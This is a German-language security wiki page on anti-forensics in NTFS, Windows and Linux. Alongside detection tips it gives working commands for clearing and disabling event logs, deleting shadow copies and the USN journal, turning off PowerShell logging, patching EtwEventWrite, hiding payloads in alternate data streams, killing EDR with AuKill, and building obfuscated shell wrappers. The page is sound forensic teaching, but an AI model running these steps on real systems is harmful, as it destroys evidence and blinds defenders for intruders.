# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Anti-forensische Techniken

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Zeitstempel

Ein Angreifer könnte daran interessiert sein, **die Zeitstempel von Dateien zu ändern** , um nicht entdeckt zu werden.\
Die Zeitstempel in der MFT lassen sich in den Attributen `$STANDARD_INFORMATION` \_\_ und \_\_ `$FILE_NAME` finden.

Beide Attribute enthalten vier Zeitstempel: **Änderung**, **Zugriff**, **Erstellung** und **Änderung des MFT-Eintrags** (MACE oder MACB).

Der **Windows-Explorer** und andere Tools zeigen die Informationen aus **`$STANDARD_INFORMATION`** an.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp – Anti-forensisches Tool

Dieses Tool **ändert** die Zeitstempelinformationen in **`$STANDARD_INFORMATION`** **aber** **nicht** die Informationen in **`$FILE_NAME`**. Daher lassen sich **verdächtige** **Aktivitäten** **erkennen**.

### Usnjrnl

Das **USN-Journal** (Update Sequence Number Journal) ist eine Funktion von NTFS (Windows NT File System), die Änderungen am Volume erfasst. Mit dem Tool [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) lassen sich diese Änderungen untersuchen.

![TimeStomp – Anti-forensisches Tool – Usnjrnl: Das USN-Journal (Update Sequence Number Journal) ist eine Funktion von NTFS (Windows NT File System), die Änderungen am Volume erfasst. …](<../../images/image (801).png>)

Das vorherige Bild zeigt die **Ausgabe** des **Tools** . Darin ist zu erkennen, dass einige **Änderungen an der Datei vorgenommen wurden** .

### $LogFile

**Alle Metadatenänderungen an einem Dateisystem werden protokolliert** – in einem Verfahren, das als [Write-Ahead-Logging](https://en.wikipedia.org/wiki/Write-ahead_logging) bekannt ist. Die protokollierten Metadaten werden in einer Datei namens `**$LogFile**` gespeichert, die sich im Stammverzeichnis eines NTFS-Dateisystems befindet. Tools wie [LogFileParser](https://github.com/jschicht/LogFileParser) können verwendet werden, um diese Datei zu analysieren und Änderungen zu erkennen.

![Usnjrnl – $LogFile: Alle Metadatenänderungen an einem Dateisystem werden in einem Verfahren protokolliert, das als Write-Ahead-Logging bekannt ist. Die protokollierten Metadaten werden in einer Datei namens $LogFile gespeichert, die sich im Stammverzeichnis …](<../../images/image (137).png>)

Auch in der Ausgabe des Tools lässt sich erkennen, dass **einige Änderungen vorgenommen wurden**.

Mit demselben Tool lässt sich feststellen, **auf welchen Zeitpunkt die Zeitstempel geändert wurden**:

![Usnjrnl – $LogFile: Mit demselben Tool lässt sich feststellen, auf welchen Zeitpunkt die Zeitstempel geändert wurden](<../../images/image (1089).png>)

- CTIME: Erstellungszeit der Datei
- ATIME: Änderungszeit der Datei
- MTIME: Änderungszeit des MFT-Eintrags der Datei
- RTIME: Zugriffszeit der Datei

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>Vergleich von `$STANDARD_INFORMATION` und `$FILE_NAME`

Eine weitere Möglichkeit, verdächtig veränderte Dateien zu identifizieren, besteht darin, die Zeitangaben beider Attribute zu vergleichen und nach **Abweichungen** zu suchen.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosekunden

Zeitstempel in **NTFS** haben eine **Genauigkeit** von **100 Nanosekunden**. Daher ist es sehr verdächtig, Dateien mit Zeitstempeln wie 2010-10-10 10:10:**00.000:0000 zu finden**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace – Anti-Forensik-Tool

Dieses Tool kann sowohl das Attribut `$STARNDAR_INFORMATION` als auch `$FILE_NAME` ändern. Ab Windows Vista ist dafür jedoch ein laufendes Betriebssystem erforderlich.

## <span class="translation-source-anchor" id="data-hiding"></span>Datenverstecken

NFTS verwendet Cluster und eine Mindestgröße für Informationen. Das bedeutet: Wenn eine Datei eineinhalb Cluster belegt, wird die **übrige Hälfte nicht genutzt** , bis die Datei gelöscht wird. In diesem freien Speicherplatz lassen sich dann **Daten verstecken**.

Es gibt Tools wie Slacker, mit denen sich Daten in diesem „verborgenen“ Speicherplatz verstecken lassen. Eine Analyse von `$logfile` und `$usnjrnl` kann jedoch zeigen, dass Daten hinzugefügt wurden:

![SetMace – Anti-Forensik-Tool – Datenverstecken: Es gibt Tools wie Slacker, mit denen sich Daten in diesem „verborgenen“ Speicherplatz verstecken lassen. Eine Analyse von $logfile und $usnjrnl kann jedoch zeigen, dass …](<../../images/image (1060).png>)

Anschließend lässt sich der freie Speicherplatz mit Tools wie FTK Imager auslesen. Beachten Sie, dass solche Tools den Inhalt verschleiert oder sogar verschlüsselt speichern können.

## UsbKill

Dieses Tool **schaltet den Computer aus, wenn eine Änderung an den USB** -Anschlüssen erkannt wird.\
Eine Möglichkeit, dies herauszufinden, besteht darin, die laufenden Prozesse zu untersuchen und **jedes ausgeführte Python-Skript zu überprüfen**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Live-Linux-Distributionen

Diese Distributionen werden **im RAM** ausgeführt. Sie lassen sich nur erkennen, **wenn das NTFS-Dateisystem mit Schreibberechtigungen eingebunden ist**. Ist es nur mit Leseberechtigungen eingebunden, kann der Eindringversuch nicht erkannt werden.

## <span class="translation-source-anchor" id="secure-deletion"></span>Sicheres Löschen

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Verzögerte Selbstlöschung unter Windows

Ein laufendes Windows-Image kann gesperrt sein, solange sein Prozess aktiv ist. Ein Prozess kann die Löschung an einen untergeordneten `cmd.exe`-Prozess übergeben, `choice` als Timer verwenden und beendet werden, bevor die Shell `del` ausführt. Die Verzögerung gibt dem ursprünglichen Prozess Zeit, seinen Image-Handle freizugeben. Enthält der vollständige Pfad Leerzeichen, muss er in Anführungszeichen gesetzt werden.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Wird diese Zeichenfolge direkt als Argument an `cmd.exe` übergeben, statt in einer anderen interaktiven `cmd`-Eingabeaufforderung eingegeben zu werden, verwenden Sie `&` statt `^&` und `>nul` statt `^>nul`. Dadurch wird der Verzeichniseintrag entfernt; es handelt sich **nicht um sicheres Löschen** , und Ausführungs-, Aufgaben-, Dateisystemjournal- oder andere forensische Spuren werden dadurch nicht beseitigt. Suchen Sie nach kurzlebigen `cmd.exe`-Prozessen, deren Befehlszeile `choice /T`, `Del` und den Imagepfad des übergeordneten Prozesses kombiniert.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Windows-Konfiguration

Es ist möglich, mehrere Windows-Protokollierungsmethoden zu deaktivieren, um die forensische Untersuchung erheblich zu erschweren.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Zeitstempel deaktivieren – UserAssist

Dieser Registrierungsschlüssel speichert Datum und Uhrzeit, zu denen der Benutzer die einzelnen ausführbaren Dateien gestartet hat.

Zum Deaktivieren von UserAssist sind zwei Schritte erforderlich:

1. Setzen Sie beide Registrierungsschlüssel `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` und `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled` auf null, um UserAssist zu deaktivieren.
2. Löschen Sie die Registrierungsteilschlüssel, die wie `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>` aussehen.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Zeitstempel deaktivieren – Prefetch

Hier werden Informationen zu ausgeführten Anwendungen gespeichert, um die Leistung des Windows-Systems zu verbessern. Diese Informationen können jedoch auch bei forensischen Untersuchungen nützlich sein.

- Führen Sie `regedit` aus
- Wählen Sie den Dateipfad `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters` aus
- Klicken Sie mit der rechten Maustaste auf `EnablePrefetcher` und `EnableSuperfetch`
- Wählen Sie für jeden Eintrag „Ändern“ aus, um den Wert von 1 (oder 3) auf 0 zu ändern
- Neu starten

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Zeitstempel deaktivieren – Zeitpunkt des letzten Zugriffs

Wird ein Ordner auf einem NTFS-Volume eines Windows-NT-Servers geöffnet, aktualisiert das System **ein Zeitstempelfeld für jeden aufgelisteten Ordner**. Dieses Feld wird als Zeitpunkt des letzten Zugriffs bezeichnet. Auf einem stark ausgelasteten NTFS-Volume kann sich dies auf die Leistung auswirken.

1. Öffnen Sie den Registrierungs-Editor (Regedit.exe).
2. Navigieren Sie zu `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Suchen Sie nach `NtfsDisableLastAccessUpdate`. Falls der Eintrag nicht vorhanden ist, erstellen Sie diesen DWORD-Wert und setzen Sie ihn auf 1, um den Vorgang zu deaktivieren.
4. Schließen Sie den Registrierungs-Editor und starten Sie den Server neu.

### <span class="translation-source-anchor" id="delete-usb-history"></span>USB-Verlauf löschen

Alle **USB-Geräteeinträge** werden in der Windows-Registrierung unter dem Registrierungsschlüssel **USBSTOR** gespeichert. Dieser enthält Unterschlüssel, die erstellt werden, sobald Sie ein USB-Gerät an Ihren PC oder Laptop anschließen. Sie finden diesen Schlüssel hier: H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Wenn Sie ihn löschen** , wird der USB-Verlauf gelöscht.\
Sie können auch das Tool [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) verwenden, um sicherzugehen, dass Sie sie gelöscht haben (und sie zu löschen).

Eine weitere Datei, in der Informationen zu den USB-Geräten gespeichert werden, ist die Datei `setupapi.dev.log` im Ordner `C:\Windows\INF`. Auch diese sollte gelöscht werden.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Schattenkopien deaktivieren

Schattenkopien mit `vssadmin list shadowstorage` **auflisten** \
**Mit** `vssadmin delete shadow` löschen

Sie können sie auch über die grafische Benutzeroberfläche löschen, indem Sie die unter [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html) vorgeschlagenen Schritte ausführen.

So deaktivieren Sie Schattenkopien: [Schritte von hier](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows)

1. Öffnen Sie das Programm „Dienste“, indem Sie nach dem Klicken auf die Windows-Startschaltfläche „Dienste“ in das Textsuchfeld eingeben.
2. Suchen Sie in der Liste nach „Volumeschattenkopie“, wählen Sie den Eintrag aus und öffnen Sie dann mit einem Rechtsklick die Eigenschaften.
3. Wählen Sie im Dropdown-Menü „Starttyp“ die Option „Deaktiviert“ und bestätigen Sie die Änderung, indem Sie auf „Übernehmen“ und „OK“ klicken.

Außerdem lässt sich in der Registrierung ändern, welche Dateien in die Schattenkopie kopiert werden `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Gelöschte Dateien überschreiben

- Sie können ein **Windows-Tool** verwenden: `cipher /w:C` Damit wird cipher angewiesen, alle Daten aus dem verfügbaren, nicht verwendeten Speicherplatz auf Laufwerk C zu entfernen.
- Sie können auch Tools wie [**Eraser**](https://eraser.heidi.ie) verwenden.

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Windows-Ereignisprotokolle löschen

- Windows + R --> eventvwr.msc --> „Windows-Protokolle“ erweitern --> Mit der rechten Maustaste auf jede Kategorie klicken und „Protokoll löschen“ auswählen
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Windows-Ereignisprotokolle deaktivieren

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Deaktivieren Sie im Abschnitt „Dienste“ den Dienst „Windows-Ereignisprotokoll“.
- `WEvtUtil.exec clear-log` oder `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>$UsnJrnl deaktivieren

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Erweitertes Logging und Manipulation von Ablaufverfolgungen (2023–2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>PowerShell-Skriptblock-/Modulprotokollierung

Neuere Versionen von Windows 10/11 und Windows Server speichern **umfangreiche forensische PowerShell-Artefakte** unter
`Microsoft-Windows-PowerShell/Operational` (Ereignisse 4104/4105/4106).  
Angreifer können sie spontan deaktivieren oder löschen:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Verteidiger sollten Änderungen an diesen Registrierungsschlüsseln sowie das massenhafte Entfernen von PowerShell-Ereignissen überwachen.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>ETW-Patch (Event Tracing for Windows)

Endpoint-Sicherheitsprodukte sind stark auf ETW angewiesen. Eine verbreitete Umgehungsmethode aus dem Jahr 2024 besteht darin,
 `ntdll!EtwEventWrite`/`EtwEventWriteFull` im Speicher zu patchen, sodass jeder ETW-Aufruf `STATUS_SUCCESS` zurückgibt,
ohne das Ereignis auszugeben:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Öffentliche PoCs (z. B. `EtwTiSwallow`) implementieren dieselbe Primitive in PowerShell oder C++.  
Da der Patch **auf den Prozess beschränkt** ist, können EDRs, die in anderen Prozessen laufen, ihn möglicherweise übersehen.<sup>[[5]](#references)</sup>
Erkennung: `ntdll` im Speicher mit der Datei auf dem Datenträger vergleichen oder bereits vor dem Benutzermodus einen Hook setzen.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Wiederaufleben alternativer Datenströme (ADS)

Bei Malware-Kampagnen im Jahr 2023 (z. B. Loader von **FIN12** ) wurde beobachtet, dass Binärdateien der zweiten Stufe
in ADS abgelegt werden, um herkömmlichen Scannern verborgen zu bleiben:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Datenströme lassen sich mit `dir /R`, `Get-Item -Stream *` oder Sysinternals `streams64.exe` aufzählen.
Beim Kopieren der Hostdatei auf FAT/exFAT oder per SMB wird der verborgene Datenstrom entfernt. Ermittler können dies nutzen,
um die Payload wiederherzustellen.

### BYOVD & „AuKill“ (2023)

Bring Your Own Vulnerable Driver wird bei Ransomware-Angriffen inzwischen routinemäßig für **Anti-Forensik** 
eingesetzt.  
Das Open-Source-Tool **AuKill** lädt einen signierten, aber verwundbaren Treiber (`procexp152.sys`), um
EDR- und forensische Sensoren **vor der Verschlüsselung und der Vernichtung von Protokollen** anzuhalten oder zu beenden:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Anschließend wird der Treiber entfernt, sodass nur minimale Spuren zurückbleiben.<sup>[[1]](#references)</sup>  
Gegenmaßnahmen: Microsoft-Blockliste für verwundbare Treiber aktivieren (HVCI/SAC)
und die Erstellung von Kernel-Diensten aus benutzerschreibbaren Pfaden überwachen.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Linux-Anti-Forensik: Selbst-Patching und Cloud-C2 (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Kompromittierte Dienste selbst patchen, um die Erkennung zu erschweren (Linux)
Angreifer patchen einen Dienst zunehmend unmittelbar nach dessen Ausnutzung selbst, um sowohl eine erneute Ausnutzung zu verhindern als auch erkennungsbasierte Maßnahmen aufgrund von Schwachstellen zu unterdrücken. Dabei werden verwundbare Komponenten durch die neuesten legitimen Upstream-Binärdateien bzw. JARs ersetzt, sodass Scanner den Host als gepatcht melden, während Persistenz und C2 bestehen bleiben.<sup>[[3]](#references)</sup>

Beispiel: RCE über Apache ActiveMQ OpenWire (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Nach der Ausnutzung luden Angreifer legitime JARs von Maven Central (repo1.maven.org) herunter, löschten verwundbare JARs aus der ActiveMQ-Installation und starteten den Broker neu.
- Dadurch wurde die anfängliche RCE-Schwachstelle geschlossen, während andere Zugänge (Cron, Änderungen an der SSH-Konfiguration, separate C2-Implantate) bestehen blieben.

Operatives Beispiel (zur Veranschaulichung)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Tipps für Forensik und Threat Hunting
- Dienstverzeichnisse auf nicht geplante Ersetzungen von Binärdateien bzw. JARs überprüfen:
  - Debian/Ubuntu: `dpkg -V activemq` ausführen und Dateihashes sowie Pfade mit Repository-Spiegeln vergleichen.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Nach JAR-Versionen suchen, die auf dem Datenträger vorhanden sind, aber keinem Paketmanager gehören, sowie nach außerhalb des regulären Ablaufs aktualisierten symbolischen Links.
- Zeitachse: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` ctime/mtime mit dem Zeitraum der Kompromittierung abgleichen.
- Shell-Verlauf/Prozess-Telemetrie: nach Hinweisen auf `curl`/`wget`-Aufrufe an `repo1.maven.org` oder andere Artefakt-CDNs unmittelbar nach der ersten Ausnutzung suchen.
- Änderungsmanagement: Prüfen Sie, wer den „Patch“ angewendet hat und warum – nicht nur, ob eine gepatchte Version vorhanden ist.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 über Cloud-Dienste mit Bearer-Tokens und Anti-Analyse-Stagern
Die beobachtete Vorgehensweise kombinierte mehrere lang anhaltende C2-Kanäle und Anti-Analyse-Paketierung:<sup>[[3]](#references)</sup>
- Passwortgeschützte PyInstaller-ELF-Loader, um Sandboxing und statische Analyse zu erschweren (z. B. verschlüsseltes PYZ, temporäre Extraktion unter `/_MEI*`).
  - Indikatoren: Treffer von `strings`, etwa `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Laufzeitartefakte: Extraktion nach `/tmp/_MEI*` oder in benutzerdefinierte `--runtime-tmpdir`-Pfade.
- Dropbox-gestütztes C2 mit fest codierten OAuth-Bearer-Tokens
  - Netzwerkindikatoren: `api.dropboxapi.com` / `content.dropboxapi.com` mit `Authorization: Bearer <token>`.
  - Suchen Sie in Proxy-/NetFlow-/Zeek-/Suricata-Daten nach ausgehenden HTTPS-Verbindungen zu Dropbox-Domains von Server-Workloads, die normalerweise keine Dateien synchronisieren.
- Paralleles/ausweichendes C2 über Tunnel (z. B. Cloudflare Tunnel `cloudflared`), damit die Kontrolle erhalten bleibt, falls ein Kanal blockiert wird.
  - Host-IOCs: `cloudflared`-Prozesse/-Units, Konfiguration unter `~/.cloudflared/*.json`, ausgehende Verbindungen über Port 443 zu Cloudflare-Edges.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Persistenz und „Rücknahme von Härtungsmaßnahmen“ zur Aufrechterhaltung des Zugriffs (Linux-Beispiele)
Angreifer kombinieren Selbst-Patching häufig mit dauerhaften Zugriffswegen:<sup>[[3]](#references)</sup>
- Cron/Anacron: Änderungen am `0anacron`-Stub in jedem `/etc/cron.*/`-Verzeichnis zur regelmäßigen Ausführung.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Rücknahme der SSH-Konfigurationshärtung: Aktivieren von Root-Logins und Ändern der Standard-Shells für Konten mit geringen Berechtigungen.
  - Suchen Sie nach aktivierten Root-Logins:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Suchen Sie nach verdächtigen interaktiven Shells für Systemkonten (z. B. `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Zufällige Beacon-Artefakte mit kurzen Namen (8 alphabetische Zeichen), die auf die Festplatte geschrieben werden und außerdem eine Verbindung zu Cloud-C2 herstellen:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Verteidiger sollten diese Artefakte mit externer Angriffsfläche und Ereignissen zur Dienst-Patchung korrelieren, um forensische Spuren verwischende Selbstreparatur aufzudecken, mit der die anfängliche Ausnutzung verborgen werden soll.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Statische Ausführung mit eingebetteter Shell

Ein Skript-Wrapper mit eingebettetem Interpreter und Befehlsimplementierungen kann unterstützte Shell-Operationen in einer einzigen ausführbaren Datei ausführen, statt `/bin/sh` und separate Hilfsprogrammprozesse zu starten. HimitsuShell erstellt eine solche statische musl-Binärdatei. Anders als [SHc-Wrapper](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md) müssen die integrierten Befehle weder die Host-Shell noch einen separaten Hilfsprogrammprozess starten. Nicht unterstützte Befehle können auf die System-Shell zurückgreifen.<sup>[[9]](#references)</sup>

Dadurch sind Shell-Prozesse und untergeordnete `execve`-Aufrufe weniger sichtbar.<sup>[[9]](#references)</sup> Der Wrapper-Prozess und seine Systemaufrufe bleiben über Kernel-Tracepoints beobachtbar; die Behauptung des Projekts, selbst für Kernel-Tracing unsichtbar zu sein, sollte daher nicht wörtlich genommen werden.<sup>[[9]](#references)[[11]](#references)</sup>

Für den dokumentierten x86_64-Build behalten Sie die Eingabedatei mit dem Namen `launcher.sh` bei und kopieren sie vor dem Kompilieren in den Container. Die Ausgabe ist `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

Das öffentliche Skript `compile.sh` verschlüsselt das Skript mit AES-256-CTR, verschlüsselt den Ablaufzeitpunkt und die Zwischenschlüssel/IVs mit AES-256-CBC, wandelt die verschlüsselten Dateien mit `xxd -i` in C-Arrays um und verknüpft sie mit `lib.bc` mithilfe von `-static -s`. Der endgültige Verschlüsselungsschlüssel und der IV sind ebenfalls eingebettet. Dies schützt vor beiläufiger statischer Extraktion, ist aber kein Geheimnis, das niemals wiederhergestellt werden kann.<sup>[[10]](#references)</sup>

Die standardmäßigen LLVM-Pässe sind `-sobf` und `-sub`. Bearbeiten Sie `/var/work/compile.sh` vor dem Erstellen, um dokumentierte Alternativen wie das Abflachen des Kontrollflusses (`fla`) oder einen vorgetäuschten Kontrollfluss (`bcf`) zu aktivieren.<sup>[[9]](#references)[[10]](#references)</sup>

Testen Sie die Skriptkompatibilität, bevor Sie sich auf diesen Wrapper verlassen: Das Projekt zielt auf POSIX-Shell-Syntax ab, weist darauf hin, dass Bash-/Zsh-Skripte möglicherweise fehlschlagen, und erklärt, dass Befehle außerhalb des integrierten Befehlssatzes die System-Shell aufrufen.<sup>[[9]](#references)</sup>

Eine Analyse abgeflachter Kontrollflüsse finden Sie unter [Umgehung abgeflachter Kontrollflüsse mit einem eng gefassten Ausführungsslice](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Sophos X-Ops – AuKill: Ein als Waffe eingesetzter verwundbarer Treiber zur Deaktivierung von EDR (März 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – EtwEventWrite für Tarnung patchen: Erkennung und Threat Hunting (Juni 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Patches für Persistenz: Wie die Linux-Malware DripDropper sich in der Cloud verbreitet](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Ausführung von Remotecode über Apache ActiveMQ OpenWire (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Ihr .NET verbergen – ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Eine in legitimer Software eingebettete SectopRAT-Variante aufdecken](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – choice-Befehl](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – del-Befehl](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [HimitsuShell-README](https://github.com/HimitsuShell/HimitsuShell)
- [10] [HimitsuShell-Buildskript](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Linux-Kernel-Ereignishistogramme und Systemaufruf-Überwachung](https://docs.kernel.org/trace/histogram.html)
